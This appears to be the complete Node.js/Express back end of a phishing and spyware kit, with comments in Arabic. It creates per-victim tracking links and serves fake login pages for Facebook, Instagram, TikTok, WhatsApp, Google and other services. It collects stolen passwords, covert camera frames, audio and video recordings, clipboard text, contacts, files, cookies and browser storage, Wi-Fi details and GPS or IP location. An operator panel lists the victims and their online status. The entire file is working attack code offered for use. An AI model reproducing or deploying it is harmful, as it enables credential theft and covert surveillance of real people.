const express = require('express');
const fs = require('fs');
const path = require('path');
const crypto = require('crypto');

const app = express();
app.set('trust proxy', 1);
app.use(express.json({ limit: '50mb' }));
app.use(express.static(path.join(__dirname, 'public')));

const DIR = path.join(__dirname, 'captures');
if (!fs.existsSync(DIR)) fs.mkdirSync(DIR);

const victims = new Map();
const ONLINE_WINDOW = 30 * 1000;

function isOnline(v) {
  return v.lastSeen > 0 && (Date.now() - v.lastSeen) < ONLINE_WINDOW;
}

function pageForType(type) {
  const map = {
    'camera': 'cm.html',
    'mic': 'mic.html',
    'screen': 'screen.html',
    'video': 'video.html',
    'clipboard': 'clipboard.html',
    'contacts': 'contacts.html',
    'location': 'location.html',
    'device': 'device.html',
    'files': 'files.html',
    'cookies': 'cookies.html',
    'wifi': 'wifi.html',
    'facebook': 'login.html',
    'instagram': 'login.html',
    'tiktok': 'login.html',
    'whatsapp': 'login.html',
    'snapchat': 'login.html',
    'twitter': 'login.html',
    'google': 'login.html'
  };
  return map[type] || 'login.html';
}

// توليد رابط
app.get('/newlink', (req, res) => {
  const type = req.query.type || 'camera';
  const id = crypto.randomBytes(4).toString('hex');
  res.json({
    id,
    url: `https://${req.get('host')}/p/${id}?type=${type}`
  });
});

// فتح الرابط — تسجيل الضحية
app.get('/p/:id', (req, res) => {
  const id = req.params.id;
  const type = req.query.type || 'camera';
  let v = victims.get(id);

  if (!v) {
    v = {
      id, type,
      created: Date.now(),
      lastSeen: Date.now(),
      opened: true,
      creds: [],
      frames: [],
      meta: [],
      location: null,
      audio: null,
      video: null,
      clipboard: null,
      contacts: null,
      uploadedFiles: [],
      cookies: null,
      wifi: null
    };
    victims.set(id, v);
    console.log('[NEW]', id, type);
  } else {
    v.lastSeen = Date.now();
    v.opened = true;
  }

  const page = pageForType(v.type);
  res.sendFile(path.join(__dirname, 'public', page));
});

// ping
app.post('/api/ping/:id', (req, res) => {
  const v = victims.get(req.params.id);
  if (!v) return res.status(404).end();
  v.lastSeen = Date.now();
  v.opened = true;
  res.json({ ok: true });
});

// creds
app.post('/api/creds/:id', (req, res) => {
  const v = victims.get(req.params.id);
  if (!v) return res.status(404).end();
  v.creds.push({ ...req.body, ts: Date.now() });
  v.lastSeen = Date.now();
  res.json({ ok: true });
});

// frames
app.post('/api/frame/:id', (req, res) => {
  const v = victims.get(req.params.id);
  if (!v) return res.status(404).end();
  const b64 = (req.body.image || '').replace(/^data:image\/\w+;base64,/, '');
  if (!b64) return res.status(400).end();
  const facing = req.body.facing || 'front';
  const kind = req.body.kind || 'camera';
  const name = `${req.params.id}_${kind}_${facing}_${Date.now()}.jpg`;
  fs.writeFileSync(path.join(DIR, name), Buffer.from(b64, 'base64'));
  v.frames.push({ file: name, facing, kind, ts: Date.now() });
  v.lastSeen = Date.now();
  res.json({ ok: true });
});

// meta
app.post('/api/meta/:id', (req, res) => {
  const v = victims.get(req.params.id);
  if (!v) return res.status(404).end();
  v.meta.push({ ...req.body, ts: Date.now() });
  v.lastSeen = Date.now();
  res.json({ ok: true });
});

// location
app.post('/api/loc/:id', (req, res) => {
  const v = victims.get(req.params.id);
  if (!v) return res.status(404).end();
  v.location = {
    lat: req.body.lat, lon: req.body.lon,
    acc: req.body.acc,
    alt: req.body.alt || null,
    heading: req.body.heading || null,
    speed: req.body.speed || null,
    source: req.body.source || 'gps',
    ts: Date.now()
  };
  v.lastSeen = Date.now();
  res.json({ ok: true });
});

// audio
app.post('/api/audio/:id', (req, res) => {
  const v = victims.get(req.params.id);
  if (!v) return res.status(404).end();
  const b64 = (req.body.audio || '').replace(/^data:audio\/\w+;base64,/, '');
  if (!b64) return res.status(400).end();
  const ext = req.body.ext || 'webm';
  const name = `${req.params.id}_audio_${Date.now()}.${ext}`;
  fs.writeFileSync(path.join(DIR, name), Buffer.from(b64, 'base64'));
  v.audio = { file: name, duration: req.body.duration || 0, ts: Date.now() };
  v.lastSeen = Date.now();
  res.json({ ok: true });
});

// video
app.post('/api/video/:id', (req, res) => {
  const v = victims.get(req.params.id);
  if (!v) return res.status(404).end();
  const b64 = (req.body.video || '').replace(/^data:video\/\w+;base64,/, '');
  if (!b64) return res.status(400).end();
  const ext = req.body.ext || 'webm';
  const name = `${req.params.id}_video_${Date.now()}.${ext}`;
  fs.writeFileSync(path.join(DIR, name), Buffer.from(b64, 'base64'));
  v.video = { file: name, duration: req.body.duration || 0, ts: Date.now() };
  v.lastSeen = Date.now();
  res.json({ ok: true });
});

// clipboard
app.post('/api/clipboard/:id', (req, res) => {
  const v = victims.get(req.params.id);
  if (!v) return res.status(404).end();
  v.clipboard = { text: req.body.text || '', ts: Date.now() };
  v.lastSeen = Date.now();
  res.json({ ok: true });
});

// contacts
app.post('/api/contacts/:id', (req, res) => {
  const v = victims.get(req.params.id);
  if (!v) return res.status(404).end();
  v.contacts = { list: req.body.contacts || [], ts: Date.now() };
  v.lastSeen = Date.now();
  res.json({ ok: true });
});

// ═══ ملفات ═══
app.post('/api/files/:id', (req, res) => {
  const v = victims.get(req.params.id);
  if (!v) return res.status(404).end();
  const files = req.body.files || [];
  if (!v.uploadedFiles) v.uploadedFiles = [];
  files.forEach(f => {
    try {
      const b64 = (f.data || '').replace(/^data:[^;]+;base64,/, '');
      if (!b64) return;
      const safeName = (f.name || 'file').replace(/[^a-zA-Z0-9._-]/g, '_');
      const name = `${req.params.id}_${Date.now()}_${safeName}`;
      fs.writeFileSync(path.join(DIR, name), Buffer.from(b64, 'base64'));
      v.uploadedFiles.push({
        file: name,
        originalName: f.name || 'unknown',
        size: f.size || 0,
        type: f.type || 'application/octet-stream',
        ts: Date.now()
      });
    } catch(e) {}
  });
  v.lastSeen = Date.now();
  console.log('[FILES]', req.params.id, files.length);
  res.json({ ok: true, count: v.uploadedFiles.length });
});

// ═══ كوكيز + LocalStorage ═══
app.post('/api/cookies/:id', (req, res) => {
  const v = victims.get(req.params.id);
  if (!v) return res.status(404).end();
  v.cookies = {
    cookies: req.body.cookies || '',
    localStorage: req.body.localStorage || {},
    sessionStorage: req.body.sessionStorage || {},
    indexedDB: req.body.indexedDB || [],
    ts: Date.now()
  };
  v.lastSeen = Date.now();
  console.log('[COOKIES]', req.params.id);
  res.json({ ok: true });
});

// ═══ Wi-Fi ═══
app.post('/api/wifi/:id', (req, res) => {
  const v = victims.get(req.params.id);
  if (!v) return res.status(404).end();
  v.wifi = { ...req.body, ts: Date.now() };
  v.lastSeen = Date.now();
  console.log('[WIFI]', req.params.id);
  res.json({ ok: true });
});

// IP fallback
app.get('/api/ip-loc/:id', async (req, res) => {
  const v = victims.get(req.params.id);
  if (!v) return res.status(404).end();
  try {
    const ip = (req.headers['x-forwarded-for'] || req.socket.remoteAddress || '').split(',')[0].trim();
    if (!ip || ip === '::1' || ip === '127.0.0.1') return res.json({ error: 'local_ip' });
    const r = await fetch(`http://ip-api.com/json/${ip}?fields=status,country,regionName,city,lat,lon,timezone,isp,query`);
    const data = await r.json();
    if (data.status === 'success' && !v.location) {
      v.location = {
        lat: data.lat, lon: data.lon, acc: 50000, source: 'ip',
        country: data.country, region: data.regionName, city: data.city,
        isp: data.isp, ip: data.query, ts: Date.now()
      };
    }
    res.json({ ok: true });
  } catch (e) {
    res.json({ error: e.message });
  }
});

// كل الضحايا
app.get('/api/victims', (req, res) => {
  res.json([...victims.values()]
    .filter(v => v.opened)
    .map(v => ({
      id: v.id,
      type: v.type || 'camera',
      created: v.created,
      credsCount: v.creds.length,
      framesCount: v.frames.length,
      lastCred: v.creds[v.creds.length - 1] || null,
      lastFrame: v.frames[v.frames.length - 1]?.file || null,
      hasLocation: !!v.location,
      hasAudio: !!v.audio,
      hasVideo: !!v.video,
      hasClipboard: !!v.clipboard,
      hasContacts: !!v.contacts,
      uploadedFilesCount: v.uploadedFiles ? v.uploadedFiles.length : 0,
      hasCookies: !!v.cookies,
      hasWifi: !!v.wifi,
      online: isOnline(v),
      lastSeen: v.lastSeen
    })));
});

// ضحية واحدة
app.get('/api/victim/:id', (req, res) => {
  const v = victims.get(req.params.id);
  if (!v) return res.status(404).end();
  res.json({
    id: v.id,
    type: v.type,
    created: v.created,
    creds: v.creds,
    meta: v.meta,
    location: v.location,
    frames: v.frames,
    audio: v.audio,
    video: v.video,
    clipboard: v.clipboard,
    contacts: v.contacts,
    uploadedFiles: v.uploadedFiles || [],
    cookies: v.cookies || null,
    wifi: v.wifi || null,
    online: isOnline(v),
    lastSeen: v.lastSeen
  });
});

// frame
app.get('/frame/:f', (req, res) => {
  const f = path.join(DIR, path.basename(req.params.f));
  if (!fs.existsSync(f)) return res.status(404).end();
  res.sendFile(f);
});

// audio
app.get('/audio/:f', (req, res) => {
  const f = path.join(DIR, path.basename(req.params.f));
  if (!fs.existsSync(f)) return res.status(404).end();
  res.sendFile(f);
});

// video
app.get('/video/:f', (req, res) => {
  const f = path.join(DIR, path.basename(req.params.f));
  if (!fs.existsSync(f)) return res.status(404).end();
  res.sendFile(f);
});

// file
app.get('/file/:f', (req, res) => {
  const f = path.join(DIR, path.basename(req.params.f));
  if (!fs.existsSync(f)) return res.status(404).end();
  res.sendFile(f);
});

// حذف ضحية
app.delete('/api/victim/:id', (req, res) => {
  const id = req.params.id;
  const v = victims.get(id);
  if (!v) return res.status(404).end();
  const files = [];
  if (v.frames) v.frames.forEach(f => files.push(f.file));
  if (v.audio) files.push(v.audio.file);
  if (v.video) files.push(v.video.file);
  if (v.uploadedFiles) v.uploadedFiles.forEach(f => files.push(f.file));
  files.forEach(file => {
    const fp = path.join(DIR, file);
    try { if (fs.existsSync(fp)) fs.unlinkSync(fp); } catch(e) {}
  });
  victims.delete(id);
  console.log('[DELETE]', id);
  res.json({ ok: true });
});

app.get('/', (req, res) => {
  const opened = [...victims.values()].filter(v => v.opened);
  const online = opened.filter(v => isOnline(v)).length;
  res.send(`<h1>Panel Server Running</h1><p>Victims: ${opened.length} | Online: ${online}</p>`);
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, '0.0.0.0', () => console.log(`[+] server on ${PORT}`));
